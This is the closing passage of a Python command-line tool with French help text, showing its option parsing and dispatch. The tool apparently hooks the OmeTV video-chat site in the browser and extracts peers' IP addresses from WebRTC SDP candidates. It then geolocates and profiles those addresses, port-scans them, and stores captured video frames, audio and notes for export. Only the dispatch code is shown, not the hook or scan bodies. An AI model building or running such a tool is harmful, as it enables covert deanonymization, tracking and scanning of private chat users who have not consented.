                        help="chemin explicite de chrome.exe / msedge.exe")
    parser.add_argument("--debug-port", type=int, default=9222)
    parser.add_argument("--selftest", action="store_true")
    parser.add_argument("--recon", action="store_true")
    parser.add_argument("--export", action="store_true")
    parser.add_argument("--export-html", action="store_true",
                        help="rapport HTML autonome (images inline)")
    parser.add_argument("--export-json", action="store_true")
    parser.add_argument("--deep", action="store_true",
                        help="avec --ip : RDAP + BGP + multi-geo")
    parser.add_argument("--hook", action="store_true")
    parser.add_argument("--extension", action="store_true",
                        help="ecrit l'extension et affiche son chemin")
    parser.add_argument("--launch", action="store_true",
                        help="lance le navigateur OmeTv avec hook deja charge")
    parser.add_argument("--sdp", metavar="FILE")
    parser.add_argument("--ip", metavar="ADDR")
    parser.add_argument("--scan", action="store_true")
    parser.add_argument("--purge", action="store_true")
    args = parser.parse_args(argv)

    AUTO.set_debug_port(args.debug_port)
    if args.browser:
        AUTO.chrome_path = args.browser

    if args.selftest:
        return selftest()

    if args.extension:
        print(write_extension(args.port))
        return 0

    if args.launch:
        AUTO.set_port(args.port)
        out = AUTO.launch()
        print(json.dumps(out, indent=2, ensure_ascii=False))
        return 0 if out.get("ok") else 1

    if args.purge:
        with STORE.lock:
            STORE.sessions, STORE.frames, STORE.audio, STORE.notes = {}, [], [], []
            STORE.save()
        print("[=] store purge")
        return 0

    if args.hook:
        print(hook_js("http://127.0.0.1:%d" % args.port))
        return 0

    if args.ip:
        if args.deep:
            print(json.dumps(ip_intel(args.ip, deep=True), indent=2, ensure_ascii=False))
            return 0
        geo = GEO.lookup(args.ip, force=True)
        geo["pivots"] = [p["url"] for p in build_pivots(args.ip)]
        if args.scan:
            geo["open_ports"] = port_scan(args.ip)
        print(json.dumps(geo, indent=2, ensure_ascii=False))
        return 0

    if args.sdp:
        with open(args.sdp, "r", encoding="utf-8", errors="replace") as fh:
            sdp = fh.read()
        cands = parse_sdp(sdp)
        ips = sorted({c["ip"] for c in cands if c.get("ip")})
        print(json.dumps({
            "candidates": cands,
            "ips": ips,
            "geo": {ip: GEO.lookup(ip) for ip in ips if not is_private_ip(ip)},
            "fingerprint": session_fingerprint(cands),
        }, indent=2, ensure_ascii=False))
        return 0

    if args.recon:
        report = run_recon()
        for entry in report["hosts"]:
            dns = ",".join(entry.get("dns", [])) or entry.get("error", "?")
            print("%-20s %-18s status=%s" % (entry["host"], dns[:18], entry.get("http_status")))
        print("\n[=] %s" % report["path"])
        return 0

    if args.export:
        print(STORE.report_markdown())
        return 0

    if args.export_html:
        print(STORE.report_html())
        return 0

    if args.export_json:
        print(STORE.report_json())
        return 0

    return serve(args.port, not args.no_browser, not args.no_auto)


if __name__ == "__main__":
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass
    sys.exit(main())
